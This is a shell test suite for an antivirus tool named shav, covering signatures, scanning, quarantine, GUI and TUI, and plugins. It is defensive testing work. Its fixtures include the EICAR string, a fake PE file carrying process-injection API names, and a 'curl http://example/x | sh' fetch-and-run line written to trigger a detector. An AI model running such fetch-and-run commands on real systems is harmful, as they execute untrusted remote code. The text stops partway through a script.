#!/bin/sh
# tests/test_all.sh — тест-сьют shav 4.5.0: ed25519, ClamAV, ядро базы (дельты),
# selftest обоих ядер, связка (скан --json, карантин). Запускается CI и локально.
set -eu
cd "$(dirname "$0")/.."
fail() { echo "FAIL: $*" >&2; exit 1; }
T=$(mktemp -d "${TMPDIR:-/tmp}/shav-tests.XXXXXX")
trap 'rm -rf "$T"' EXIT INT TERM

echo "== 1. Ed25519: вектор RFC 8032 и перекрёстная проверка"
python3 tests/test_ed25519.py | tail -1

echo "== 2. Ed25519 CLI: keygen -> sign -> verify -> порча"
printf 'payload-shav-3.0.0' > "$T/m"
python3 lib/ed25519.py keygen "$T/sk" "$T/pk"
python3 lib/ed25519.py sign "$T/m" "$T/sk" "$T/m.sig"
[ "$(python3 lib/ed25519.py verify "$T/m" "$T/m.sig" "$(cat "$T/pk")")" = OK ] || fail "верная подпись отвергнута"
printf 'x' >> "$T/m"
if python3 lib/ed25519.py verify "$T/m" "$T/m.sig" "$(cat "$T/pk")" >/dev/null 2>&1; then
  fail "испорченная подпись прошла"
fi

echo "== 3. ClamAV -> shav"
OUT=$(python3 lib/clamav2shav.py tests/fixtures/sample.hsb tests/fixtures/sample.hdb tests/fixtures/sample.ndb)
printf '%s\n' "$OUT" | grep -q '^H|275a021bbfb6489e' || fail "hsb: нет sha256"
printf '%s\n' "$OUT" | grep -q '^R|clean-test-string|Clam.Test.Printable|' || fail "ndb: нет печатной сигнатуры"
[ "$(printf '%s\n' "$OUT" | grep -c '^[HRF]')" = 3 ] || fail "ожидали 3 записи"

echo "== 4. Сборка обоих ядер"
[ -x bin/shav-db ] || bash build.sh >/dev/null
[ -x bin/shav-scan ] || echo "!! bin/shav-scan нет (нет rustc) — скан пойдёт через Python-ядро" >&2

echo "== 5. Ядро базы: selftest/verify/дельта/dedup"
bin/shav-db selftest | grep -q 'RESULT.OK' || fail "selftest shav-db"
bin/shav-db verify db/signatures.db >/dev/null || fail "verify чистой базы"
cp db/signatures.db "$T/old.db"
grep -v 'Shav-Demo-Threat' "$T/old.db" > "$T/new.db"
printf 'R|delta-test-payload|Delta-Test|low\n' >> "$T/new.db"
bin/shav-db delta "$T/old.db" "$T/new.db" "$T/d"
grep -q -- '-H|8e0077dd' "$T/d" || fail "дельта: нет удаления"
grep -q '^+R|delta-test-payload|Delta-Test|low' "$T/d" || fail "дельта: нет добавления"
bin/shav-db apply "$T/old.db" "$T/d" "$T/merged.db"
[ "$(grep '^[HRF]' "$T/merged.db" | sort)" = "$(grep '^[HRF]' "$T/new.db" | sort)" ] || fail "дельта: состав не совпал"
printf 'R|a|One|low\nR|a|One|low\nR|b|Two|high\n' > "$T/dup.db"
bin/shav-db dedup "$T/dup.db" "$T/ded.db" | grep -q 'removed=1' || fail "dedup"

echo "== 6. Ядро скана: selftest"
if [ -x bin/shav-scan ]; then
  bin/shav-scan selftest --db db/signatures.db | grep -q 'RESULT.OK' || fail "selftest shav-scan"
else
  echo "   (bin/shav-scan не собран — selftest Rust пропущен)"
fi

echo "== 7. Связка: скан --json и карантин"
printf 'X5O!P%%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*' > "$T/e.txt"
export SHAV_CONF="$T/shav.conf" SHAV_DB="$T/db" SHAV_STATE="$T/st"
mkdir -p "$T/db" "$T/st"
rc=0; ./shav scan "$T/e.txt" --json > "$T/scan.json" || rc=$?
[ "$rc" = 1 ] || fail "скан: код $rc, ждали 1 (находка)"
python3 - "$T/scan.json" <<'PY'
import json, sys
d = json.load(open(sys.argv[1]))
assert d["threats"] >= 1, d
assert d["findings"], d
print("скан --json: %d угроз, ядро %s" % (d["threats"], d["core"]))
PY
rc=0; ./shav scan "$T/e.txt" --json --quarantine > "$T/scanq.json" || rc=$?
[ "$rc" = 1 ] || fail "скан с карантином: код $rc"
python3 - "$T/scanq.json" <<'PY'
import json, sys
d = json.load(open(sys.argv[1]))
assert d["quarantined"] >= 1, d
print("карантин через связку: %d" % d["quarantined"])
PY
./shav quarantine list | grep -q QITEM || fail "quarantine list"
QID=$(./shav quarantine list | awk -F'\t' '$1=="QITEM"{print $2; exit}')
[ -n "$QID" ] || fail "пустой id карантина"
./shav quarantine restore "$QID" >/dev/null || fail "quarantine restore"
[ -e "$T/e.txt" ] || fail "файл не вернулся из карантина"
echo "== 8. Ядро Python: selftest и скан на py (SHAV_ENGINE=py)"
command -v python3 >/dev/null 2>&1 || fail "нет python3 для core-py"
bin/shav-core-py version | grep -q 'shav-core-py' || fail "version core-py"
bin/shav-core-py selftest --db db/signatures.db | grep -q 'RESULT.OK' || fail "selftest core-py"
[ -e "$T/e.txt" ] || printf 'X5O!P%%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*' > "$T/e.txt"
rc=0; SHAV_ENGINE=py ./shav scan "$T/e.txt" --json > "$T/scanpy.json" || rc=$?
[ "$rc" = 1 ] || fail "скан на py-ядре: код $rc"
python3 - "$T/scanpy.json" <<'PY'
import json, sys
d = json.load(open(sys.argv[1]))
assert d["threats"] >= 1 and d["core"] == "py", d
print("скан на py-ядре: %d угроз, core=%s" % (d["threats"], d["core"]))
PY

echo "== 9. Сеть через ядро Python: зеркало + sha256 с сервера"
mkdir "$T/srv" && cp db/signatures.db "$T/srv/"
(cd "$T/srv" && sha256sum signatures.db > signatures.db.sha256)
python3 -m http.server 8931 --directory "$T/srv" >/dev/null 2>&1 &
SRV=$!
sleep 1
{
  echo 'db_update_url=http://127.0.0.1:9/dead.db'
  echo 'db_update_mirrors=http://127.0.0.1:8931/signatures.db'
} >> "$SHAV_CONF"
./shav db update > "$T/upd.log" 2>&1 || { cat "$T/upd.log"; fail "db update через py-ядро"; }
grep -q 'база обновлена' "$T/upd.log" || { cat "$T/upd.log"; fail "нет сообщения об обновлении"; }
grep -q 'база взята с зеркала' "$T/upd.log" || fail "зеркало не использовано"
kill "$SRV" 2>/dev/null || :

echo "== 10. Конструктор ядер (forge): py/rs/cpp"
FRG="$T/forge"; mkdir -p "$FRG"
python3 tools/coreforge.py --lang py --name demof \
  --modules hash_scan,regex_content,progress,selftest,entropy,dbl_ext \
  --out "$FRG/demof.py" --build --test || fail "forge py"
python3 tools/coreforge.py --lang py --name minif --modules hash_scan \
  --out "$FRG/minif.py" --build || fail "forge py-min"
"$FRG/minif.py" check --db db/signatures.db "$T/e.txt" | grep -q '^THREAT' || fail "forge py-min: нет детекта"
if command -v rustc >/dev/null 2>&1; then
  python3 tools/coreforge.py --lang rs --name demof --modules hash_scan,regex_content \
    --out "$FRG/demof.rs" --build --test || fail "forge rs"
else
  echo "   (rustc нет — forge rs пропущен)"
fi
if command -v g++ >/dev/null 2>&1; then
  python3 tools/coreforge.py --lang cpp --name demof --modules hash_scan,regex_content \
    --out "$FRG/demof.cpp" --build --test || fail "forge cpp"
else
  echo "   (g++ нет — forge cpp пропущен)"
fi

echo "== 11. Флагманское py-ядро: эвристики"
python3 -c 'import os; open("/tmp/shav-rnd28","wb").write(os.urandom(200_000))'
bin/shav-core-py check --db db/signatures.db --heur entropy /tmp/shav-rnd28 2>/dev/null | grep -q 'Heuristic' || fail "эвристика энтропии"
python3 - <<'PYZ'
import zipfile
with zipfile.ZipFile("/tmp/shav-evil28.zip", "w") as z:
    z.writestr("inner/e.com", "X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*")
PYZ
bin/shav-core-py check --db db/signatures.db --heur zip /tmp/shav-evil28.zip 2>/dev/null | grep -q 'zip://' || fail "скан ZIP"
head -c 8192 /dev/zero | tr '\0' 'a' > "$T/photo.jpg.exe"
bin/shav-core-py check --db db/signatures.db --heur dbl "$T/photo.jpg.exe" 2>/dev/null | grep -q 'Double-Ext' || fail "двойное расширение"
bin/shav-core-py selftest --db db/signatures.db | grep -q 'RESULT.OK' || fail "selftest py"

echo "== 12. Ядро по умолчанию: engine_default"
grep -E '^engine_default=' conf/shav.conf | grep -q '=py' || fail "conf: engine_default=py"
core=$(./shav scan "$T/e.txt" --json 2>/dev/null | python3 -c 'import json,sys;print(json.load(sys.stdin)["core"])')
echo "   дефолт (py): ядро $core"
[ "$core" = "py" ] || fail "дефолтное ядро не py ($core)"
sed -i "s|^engine_default=.*|engine_default=custom:$FRG/minif.py|" "$T/shav.conf"
core=$(./shav scan "$T/e.txt" --json 2>/dev/null | python3 -c 'import json,sys;print(json.load(sys.stdin)["core"])')
[ "$core" = "forge" ] || fail "custom-ядро не подхватило связку ($core)"
echo "   custom: связка работает на сконструированном ядре"


echo "== 13. TUI 3.0: реестр действий и smoke в pty"
N=$(python3 tui/shav_tui.py --count-actions)
echo "действий в реестре: $N"
[ "$N" -ge 300 ] || { echo "реестр < 300"; exit 1; }
OUT=$(python3 - <<'PYEOF2'
import os, pty, sys
os.environ["TERM"] = "xterm-256color"
st = pty.spawn([sys.executable, "tui/shav_tui.py", "--smoke"])
sys.exit(os.waitstatus_to_exitcode(st))
PYEOF2
) || { echo "smoke упал"; echo "$OUT" | tail -8; exit 1; }
echo "$OUT" | grep -q "SMOKE OK" || { echo "нет SMOKE OK"; echo "$OUT" | tail -8; exit 1; }
echo "$OUT" | grep "SMOKE OK"
echo "TUI smoke ok"

echo "== 14. GUI: GTK4 (12 страниц, backend-сокет) или GTK3 legacy (8 экранов)"
GTK4_OK=0
if python3 -c 'import gi; gi.require_version("Gtk","4.0"); gi.require_version("Adw","1")' 2>/dev/null \
   && command -v xvfb-run >/dev/null 2>&1; then
  GTK4_OK=1
  HOME="$T/gui-home" GDK_BACKEND=x11 xvfb-run -a -s "-screen 0 1280x900x24" \
    python3 -m gui.main --smoke || fail "GUI GTK4 smoke"
  # оболочка «Центр защиты»: все 12 страниц и узкое окно (breakpoint)
  HOME="$T/gui-home" GDK_BACKEND=x11 xvfb-run -a -s "-screen 0 900x800x24" \
    python3 -m gui.main --smoke-pages || fail "GUI: переключение 12 страниц"
  # страницы без показа окна: паспорт, настройки, живой монитор, backend
  HOME="$T/gui-home" GDK_BACKEND=x11 xvfb-run -a -s "-screen 0 1024x768x24" \
    python3 tests/test_gui.py || fail "GUI: проверки страниц"
  # ни одна страница не вызывает subprocess напрямую (только backend.py)
  for f in gui/pages/*.py; do
    grep -qE '^\s*(import subprocess|from subprocess)' "$f" && fail "GUI: $f зовёт subprocess напрямую"
  done
  grep -q 'class DashboardPage' gui/pages/dashboard.py || fail "GUI: нет dashboard"
  grep -q 'class LivePage' gui/pages/live.py || fail "GUI: нет live"
  grep -q 'class TimelinePage' gui/pages/timeline.py || fail "GUI: нет timeline"
  grep -q 'class PassportPage' gui/pages/passport.py || fail "GUI: нет passport"
  grep -q 'class AnatomyPage' gui/pages/anatomy.py || fail "GUI: нет anatomy"
  echo "GUI GTK4 smoke ok (backend.py + 12 страниц центра защиты)"
fi
if [ "$GTK4_OK" = 0 ] && python3 -c 'import gi; gi.require_version("Gtk","3.0"); from gi.repository import Gtk' 2>/dev/null \
   && command -v xvfb-run >/dev/null 2>&1; then
  mkdir -p "$T/gui-home"
  HOME="$T/gui-home" GDK_BACKEND=x11 xvfb-run -a -s "-screen 0 1280x900x24" \
    python3 gui/legacy/shav_gui.py --smoke --shots "$T/gui" >/dev/null 2>&1 || fail "GUI legacy smoke"
  for s in dashboard scan threats quarantine database log settings about; do
    [ -f "$T/gui/$s.png" ] || fail "GUI: нет скриншота $s.png"
  done
  echo "GUI GTK3 legacy smoke ok (8 экранов)"
fi
if [ "$GTK4_OK" = 0 ] && ! python3 -c 'import gi; gi.require_version("Gtk","3.0")' 2>/dev/null; then
  echo "!! GUI-тест пропущен (нет python3-gi/Gtk4+Adw и нет Gtk3)"
fi

echo "== 15. Регрессии: гонка первого запуска и коллизия карантина"
RACE="$T/race"; mkdir -p "$RACE"
for i in 1 2 3 4 5 6; do
  HOME="$RACE" ./shav version >/dev/null 2>"$RACE/e$i" &
done
wait || true
if grep -q 'File exists' "$RACE"/e* 2>/dev/null; then fail "гонка первого запуска"; fi
echo "   гонка первого запуска: без ошибок"
COLL="$T/coll"; mkdir -p "$COLL/a" "$COLL/b" "$COLL/q"
printf 'X5O!P%%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*' > "$COLL/a/evil.txt"
printf 'X5O!P%%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*' > "$COLL/b/evil.txt"
./bin/shav-core-py scan --db db/signatures.db --quar-dir "$COLL/q" --quarantine --heur none \
  "$COLL/a" "$COLL/b" > "$COLL/out" 2>/dev/null || true
[ "$(grep -c '^QMOV' "$COLL/out" || true)" = 2 ] || fail "карантин: не 2 QMOV"
[ "$(find "$COLL/q" -type f | wc -l)" = 2 ] || fail "карантин: файлы перезаписаны"
echo "   коллизия карантина: два файла сохранены"
PIPE="$T/pipe|name.txt"
printf 'X5O!P%%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*' > "$PIPE"
rc=0; SHAV_ENGINE=py ./shav scan "$PIPE" --quarantine >/dev/null 2>&1 || rc=$?
[ "$rc" = 1 ] || fail "карантин пути с |: код $rc"
QID2=$(./shav quarantine list | awk -F'\t' '$1=="QITEM"{print $2; exit}')
[ -n "$QID2" ] || fail "карантин пути с |: нет id"
./shav quarantine restore "$QID2" >/dev/null || fail "карантин пути с |: restore"
[ -e "$PIPE" ] || fail "карантин пути с |: файл не вернулся"
echo "   путь с |: восстановлен"

echo "== 16. 4.0.0: открытые источники, md5/байтовые образцы, потоки, инкремент"
DSRC="$T/dbsrc"; mkdir -p "$DSRC"
printf '275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f:68:Eicar-Sha\n' > "$DSRC/clamav-main.hsb"
printf '44d88612fea8a8f36de82e1278abb02f:68:Eicar-Md5\n' > "$DSRC/clamav-daily.hdb"
printf 'Test.Byte:0:*:58354f2150254041505b345c505a\n' > "$DSRC/custom.ndb"
printf '#\nhttps://evil.example/bad.exe\n' > "$DSRC/urlhaus.csv"
python3 lib/dbsources.py build --src "$DSRC" --out "$T/big.db" \
  --manifest "$T/big.json" >/dev/null 2>&1 || fail "dbsources build"
grep -q '^H|275a' "$T/big.db" || fail "dbsources: нет sha256"
grep -q '^M|44d88612' "$T/big.db" || fail "dbsources: нет md5"
grep -q '^B|58354f21' "$T/big.db" || fail "dbsources: нет байтового образца"
grep -q '^R|evil\\.example' "$T/big.db" || fail "dbsources: нет URL-сигнатуры"
python3 -c "import json,sys;d=json.load(open('$T/big.json'));sys.exit(0 if d['total']>=4 else 1)" \
  || fail "dbsources: манифест неполный"
python3 lib/dbsources.py audit --db "$T/big.db" >/dev/null || fail "dbsources audit"
M40="$T/t40"; mkdir -p "$M40"
printf 'X5O!P%%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*' > "$M40/eicar.txt"
printf 'clean text\n' > "$M40/clean.txt"
bin/shav-core-py scan --db "$T/big.db" --heur none "$M40" > "$T/o1" 2>&1 || true
grep -q 'Eicar-Sha' "$T/o1" || fail "4.2.0: sha256-сигнатура не сработала"
grep -q 'Eicar-Md5' "$T/o1" || fail "4.2.0: md5-сигнатура не сработала"
grep -q 'Test.Byte' "$T/o1" || fail "4.2.0: байтовый образец не сработал"
bin/shav-core-py scan --db "$T/big.db" --heur none --jobs 4 "$M40" > "$T/o2" 2>&1 || true
[ "$(grep -c '^THREAT' "$T/o1")" = "$(grep -c '^THREAT' "$T/o2")" ] \
  || fail "4.2.0: --jobs меняет число находок"
bin/shav-core-py scan --db "$T/big.db" --heur none --incremental "$T/st.json" "$M40" >/dev/null 2>&1 || true
bin/shav-core-py scan --db "$T/big.db" --heur none --incremental "$T/st.json" "$M40" > "$T/o3" 2>&1 || true
grep -q 'scanned=0' "$T/o3" || fail "4.2.0: инкрементальный скан не пропустил неизменённые"
bin/shav-core-py net doctor --url "file://$T/big.db" >/dev/null 2>&1 \
  || fail "4.2.0: net doctor падает"
P40="$T/t40pe"; mkdir -p "$P40"
python3 - "$P40" <<'PYEOF3'
import random, sys
random.seed(7)
head = bytearray(b"MZ" + b"\x00" * 0x3a) + b"PE\0\0"
head += (0x8664).to_bytes(2, "little") + (2).to_bytes(2, "little")
head += b"\x00" * 12 + (0xe0).to_bytes(2, "little") + (0x22).to_bytes(2, "little")
head += b"\x00" * (0xe0 - 2)
for nm in (b"UPX0\0\0\0\0", b"UPX1\0\0\0\0"):
    head += nm + (0x1000).to_bytes(4, "little") + (0x1000).to_bytes(4, "little")
    head += (0x1000).to_bytes(4, "little") + (0x1000).to_bytes(4, "little")
    head += b"\x00" * 12
body = bytes(random.getrandbits(8) for _ in range(6000))
body += b"VirtualAllocEx\x00WriteProcessMemory\x00CreateRemoteThread\x00"
open(sys.argv[1] + "/packed.exe", "wb").write(bytes(head) + body)
PYEOF3
bin/shav-core-py scan --db "$T/big.db" --heur pe "$P40" > "$T/o4" 2>&1 || true
grep -q 'Heuristic.PE-Packed' "$T/o4" || fail "4.2.0: PE-эвристика не сработала"
echo "   источники, md5/образцы, --jobs, инкремент, PE — ок"

echo "== 17. 4.1.0: SQLite-хранилище (lib/dbstore.py)"
Q41="$T/db41.sqlite"
python3 lib/dbstore.py migrate "$T/big.db" "$Q41" >/dev/null 2>&1 || fail "4.2.0: миграция в sqlite"
head -c 16 "$Q41" | grep -q 'SQLite format 3' || fail "4.2.0: файл не sqlite"
python3 lib/dbstore.py info "$Q41" >/dev/null || fail "4.2.0: dbstore info"
python3 lib/dbstore.py count "$Q41" >/dev/null || fail "4.2.0: dbstore count"
python3 lib/dbstore.py verify "$Q41" >/dev/null 2>&1 || fail "4.2.0: dbstore verify"
python3 lib/dbstore.py stats "$Q41" --json >/dev/null || fail "4.2.0: dbstore stats --json"
ADD41=8e0077dd7056a020afc5ad78039b4000a8b08660ac24833bfca7d4bfafe00cf9
python3 lib/dbstore.py add "$Q41" H "$ADD41" Test.Add41 high >/dev/null \
  || fail "4.2.0: dbstore add"
python3 lib/dbstore.py add "$Q41" H "$ADD41" Test.Add41 high | grep -q DBSKIP \
  || fail "4.2.0: дубликат не отсечён"
bin/shav-core-py scan --db "$Q41" --heur none "$M40" > "$T/o5" 2>&1 || true
grep -q 'Eicar-Sha' "$T/o5" || fail "4.2.0: скан по sqlite-базе не нашёл угрозу"
grep -q 'Eicar-Md5' "$T/o5" || fail "4.2.0: md5 из sqlite-базы не сработал"
python3 lib/dbstore.py export-text "$Q41" --out "$T/exp41.txt" >/dev/null \
  || fail "4.2.0: export-text"
grep -q '^H|275a' "$T/exp41.txt" || fail "4.2.0: в выгрузке нет EICAR"
mkdir -p "$T/dbd"; cp "$Q41" "$T/dbd/signatures.db"
SHAV_DB="$T/dbd" SHAV_CONF="$T/ci41.conf" ./shav db info > "$T/o6" 2>&1 \
  || fail "4.2.0: shav db info на sqlite-базе"
grep -q 'sqlite' "$T/o6" || fail "4.2.0: shav db info не распознал формат"
SHAV_DB="$T/dbd" SHAV_CONF="$T/ci41.conf" ./shav db verify >/dev/null 2>&1 \
  || fail "4.2.0: shav db verify на sqlite-базе"
SHAV_DB="$T/dbd" SHAV_CONF="$T/ci41.conf" ./shav db export-text --out "$T/exp2.txt" >/dev/null 2>&1 \
  || fail "4.2.0: shav db export-text"
grep -q '^R|' "$T/exp2.txt" || fail "4.2.0: shav db export-text пустой"
echo "   sqlite: миграция, verify, add/дедуп, скан, export, shav db — ок"

echo "== 18. 4.2.0: TUI — статус-бар и информативность"
python3 - "$PWD" <<'PYEOF4'
import importlib.util as u, os, sys
os.chdir(sys.argv[1])
spec = u.spec_from_file_location("tshav", "tui/shav_tui.py")
m = u.module_from_spec(spec)
spec.loader.exec_module(m)
assert m.overall_role({"critical": 0, "high": 0, "medium": 0, "low": 0}) == "ok"
assert m.overall_role({"critical": 0, "high": 0, "medium": 2, "low": 0}) == "warn"
assert m.overall_role({"critical": 1, "high": 0, "medium": 0, "low": 0}) == "err"
assert m.overall_role({"critical": 0, "high": 1, "medium": 4, "low": 0}) == "err"
assert len(m.SCREENS) == 19, len(m.SCREENS)
assert "net" in m.SCREENS
assert any(a["id"] == "n-doctor" for a in m.ACTIONS)
assert m.num(1234567) == "1 234 567"
assert hasattr(m, "db_is_sqlite") and hasattr(m, "upd_cached")
print("   статус-бар ok/warn/err, экран net, счётчики, SQLite — ок")
PYEOF4

echo "== 19. 4.5.0: плагины API 2 — каталог, события, управление"
P19="$T/p19"; mkdir -p "$P19/db" "$P19/scan"
cp db/signatures.db "$P19/db/signatures.db"
printf 'X5O!P%%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*' > "$P19/scan/eicar.txt"
S19="SHAV_CONF=$P19/conf SHAV_DB=$P19/db SHAV_STATE=$P19/st"
env $S19 ./shav plugin list > "$T/plist19" 2>&1 || fail "4.5.0: plugin list"
grep -q 'Плагины shav (API 2): 62' "$T/plist19" || fail "4.5.0: ждали 62 плагина"
grep -q 'jsonl_log 1.0 (api 2, вкл' "$T/plist19" || fail "4.5.0: нет jsonl_log в списке"
env $S19 ./shav plugin list --json > "$T/pjson19" 2>&1 || fail "4.5.0: plugin list --json"
python3 - "$T/pjson19" <<'PYEOF5'
import json, sys
d = json.load(open(sys.argv[1], encoding="utf-8"))
assert d["api"] == 2, d["api"]
assert d["total"] == 62, d["total"]
assert all(p["api"] == 2 for p in d["plugins"])
PYEOF5
env $S19 ./shav plugin info jsonl_log > "$T/pinfo19" 2>&1 || fail "4.5.0: plugin info"
grep -q 'on_detect' "$T/pinfo19" || fail "4.5.0: info без списка событий"
env $S19 ./shav plugin doctor > "$T/pdoc19" 2>&1 || fail "4.5.0: plugin doctor"
grep -q 'всё в порядке' "$T/pdoc19" || fail "4.5.0: doctor не подтвердил состояние"

env $S19 ./shav plugin off jsonl_log >/dev/null 2>&1 || fail "4.5.0: plugin off"
env $S19 ./shav plugin list | grep -q 'jsonl_log 1.0 (api 2, выкл' || fail "4.5.0: off не отражён"
env $S19 ./shav scan "$P19/scan" >/dev/null 2>&1 || true
[ ! -f "$P19/st/logs/threats.jsonl" ] || fail "4.5.0: выключенный плагин писал журнал"

env $S19 ./shav plugin on jsonl_log >/dev/null 2>&1 || fail "4.5.0: plugin on"
env $S19 ./shav scan "$P19/scan" >/dev/null 2>&1 || true
[ -s "$P19/st/logs/threats.jsonl" ] || fail "4.5.0: jsonl_log не пишет"
head -1 "$P19/st/logs/threats.jsonl" | python3 -m json.tool >/dev/null || fail "4.5.0: jsonl не JSON"
grep -q '"name":"EICAR' "$P19/st/logs/threats.jsonl" || fail "4.5.0: в JSONL нет находки"
head -1 "$P19/st/logs/threats.csv" | grep -q '^ts,file,name,severity,type,details' || fail "4.5.0: нет заголовка CSV"
grep -q '^.*stop scanned=' "$P19/st/logs/audit.log" || fail "4.5.0: audit_trail без post_scan"
grep -q 'high' "$P19/st/state/severity.tsv" || fail "4.5.0: severity_counter не считает"
ls "$P19/st/reports/"scan-*.md >/dev/null 2>&1 || fail "4.5.0: report_md не создал отчёт"
ls "$P19/st/reports/"scan-*.html >/dev/null 2>&1 || fail "4.5.0: report_html не создал отчёт"
grep -q 'shav_threats_total' "$P19/st/metrics/shav.prom" || fail "4.5.0: prometheus_metrics"
[ -s "$P19/st/ALERT" ] || fail "4.5.0: alert_marker"
[ -s "$P19/st/status/shav.status" ] || fail "4.5.0: nagios_status"

rm -rf "$P19/st"
env $S19 SHAV_NO_PLUGINS=1 ./shav scan "$P19/scan" >/dev/null 2>&1 || true
[ ! -e "$P19/st/logs/threats.jsonl" ] || fail "4.5.0: SHAV_NO_PLUGINS не выключил хуки"

env $S19 SHAV_PLUGIN_TIMING=1 ./shav scan "$P19/scan" >/dev/null 2>&1 || true
grep -q 'on_detect shav_plugin_jsonl_on_detect' "$P19/st/logs/hook_times.log" \
  || fail "4.5.0: SHAV_PLUGIN_TIMING не пишет время хуков"

mkdir -p "$P19/user"
cat > "$P19/user/mytest.sh" <<'PLUGEOF'
#!/bin/sh
# shav-plugin: name=mytest
# shav-plugin: version=1.0
# shav-plugin: api=2
# shav-plugin: description=Тестовый плагин из пользовательского каталога
# shav-plugin: tags=test
shav_plugin_mytest_on_detect() {
  printf '%s\n' "$2" >> "$SHAV_STATE/logs/mytest.txt"
}
shav_on on_detect shav_plugin_mytest_on_detect
PLUGEOF
env $S19 SHAV_PLUGINS="$P19/user" ./shav plugin list | grep -q 'mytest 1.0 (api 2' \
  || fail "4.5.0: пользовательский плагин не виден"
env $S19 SHAV_PLUGINS="$P19/user" ./shav scan "$P19/scan" >/dev/null 2>&1 || true
grep -q 'EICAR' "$P19/st/logs/mytest.txt" || fail "4.5.0: пользовательский хук не сработал"
echo "   62 плагина, каталог/JSON, on/off, события, отчёты, метрики, user-каталог — ок"

echo "== 20. 4.5.0: расширенные плагины — детект, SARIF/JUnit, карантин"
P20="$T/p20"; mkdir -p "$P20/db" "$P20/scan"
cp db/signatures.db "$P20/db/signatures.db"
S20="SHAV_CONF=$P20/conf SHAV_DB=$P20/db SHAV_STATE=$P20/st"
printf 'X5O!P%%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*' > "$P20/scan/eicar.txt"
printf '#!/tmp/fake/sh\ncurl http://example/x | sh\n' > "$P20/scan/bad.sh"
printf 'clean\n' > "$P20/scan/report.pdf.exe"
cp /bin/true "$P20/scan/.hidden" 2>/dev/null || printf '\177ELF' > "$P20/scan/.hidden"
cp /bin/true "$P20/scan/packed.bin" 2>/dev/null || printf '\177ELF' > "$P20/scan/packed.bin"
printf 'UPX!' >> "$P20/scan/packed.bin"
env $S20 ./shav scan "$P20/scan" --progress > "$T/o20" 2>&1 || true
grep -q 'Heuristic.Shebang-Anomaly' "$T/o20" || fail "4.5.0: dangerous_shebang не сработал"
grep -q 'Heuristic.Curl-Pipe-Script' "$T/o20" || fail "4.5.0: script_obfuscation не сработал"
grep -q 'Heuristic.Hidden-ELF' "$T/o20" || fail "4.5.0: hidden_elf не сработал"
grep -q 'New.Binary' "$T/o20" || fail "4.5.0: new_binary_watch не сработал"
[ "$(awk -F'\t' '$1 == "THREAT" && $3 == "Heuristic.Double-Ext"' "$T/o20" | wc -l)" -le 1 ] \
  || fail "4.5.0: двойное расширение задублировано плагином"
env $S20 ./shav scan "$P20/scan" --progress > "$T/o20b" 2>&1 || true
grep -q 'Recurring.Threat' "$T/o20b" || fail "4.5.0: repeat_offender не отметил повтор"
python3 - "$P20/st" <<'PYEOF6'
import glob, json, sys
import xml.etree.ElementTree as ET
st = sys.argv[1]
s = glob.glob(st + "/reports/scan-*.sarif")
j = glob.glob(st + "/reports/scan-*.json")
x = glob.glob(st + "/reports/scan-*.junit.xml")
assert s and j and x, (s, j, x)
d = json.load(open(s[0], encoding="utf-8"))
assert d["version"] == "2.1.0" and d["runs"][0]["results"], d
r = json.load(open(j[0], encoding="utf-8"))
assert r["findings"], r
t = ET.parse(x[0]).getroot()
assert int(t.get("tests")) > 0, t.get("tests")
PYEOF6
[ -s "$P20/st/reports/dashboard.html" ] || fail "4.5.0: html_dashboard пуст"
[ -s "$P20/st/reports/trend.txt" ] || fail "4.5.0: trend_weekly пуст"
Q20="$P20/q"; mkdir -p "$Q20"
printf 'X5O!P%%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*' > "$Q20/e.txt"
env $S20 ./shav scan "$Q20" --quarantine > /dev/null 2>&1 || true
grep -q '^ts,id,file,threat,severity' "$P20/st/quarantine/registry.csv" \
  || fail "4.5.0: quarantine_csv без заголовка"
grep -q 'EICAR' "$P20/st/quarantine/registry.csv" || fail "4.5.0: в реестре нет записи"
[ -s "$P20/st/quarantine/integrity.txt" ] || fail "4.5.0: quarantine_integrity не отчитался"
echo "   shebang, curl|sh, скрытый ELF, новый бинарь, SARIF/JUnit/JSON, карантин — ок"

echo "== 21. 4.5.0: plugin new, фильтры каталога, TUI-плагины"
P21="$T/p21"; mkdir -p "$P21/db" "$P21/user"
cp db/signatures.db "$P21/db/signatures.db"
S21="SHAV_CONF=$P21/conf SHAV_DB=$P21/db SHAV_STATE=$P21/st SHAV_PLUGINS=$P21/user"
env $S21 ./shav plugin new my_hook > "$T/new21" 2>&1 || fail "4.5.0: plugin new"
[ -f "$P21/user/my_hook.sh" ] || fail "4.5.0: файл заготовки не создан"
grep -q '^# shav-plugin: name=my_hook' "$P21/user/my_hook.sh" || fail "4.5.0: нет метаданных"
grep -q 'shav_on on_detect' "$P21/user/my_hook.sh" || fail "4.5.0: нет подписки на событие"
if env $S21 ./shav plugin new my_hook >/dev/null 2>&1; then
  fail "4.5.0: plugin new перезаписал существующий плагин"
fi
env $S21 ./shav plugin list --user > "$T/u21" 2>&1 || fail "4.5.0: list --user"
grep -q 'my_hook' "$T/u21" || fail "4.5.0: пользовательский плагин не виден"
env $S21 ./shav plugin list --tags log --json > "$T/t21" 2>&1 || fail "4.5.0: list --tags --json"
python3 - "$T/t21" <<'PYEOF7'
import json, sys
d = json.load(open(sys.argv[1], encoding="utf-8"))
assert d["total"] >= 3, d["total"]
assert all("log" in p["tags"].split(",") for p in d["plugins"]), d["plugins"][:2]
PYEOF7
env $S21 ./shav plugin list --tags nosuchtag > "$T/z21" 2>&1 || true
grep -q 'Плагины shav (API 2): 0' "$T/z21" || fail "4.5.0: пустой фильтр не дал 0"
python3 - "$PWD" <<'PYEOF8'
import importlib.util as u, os, sys
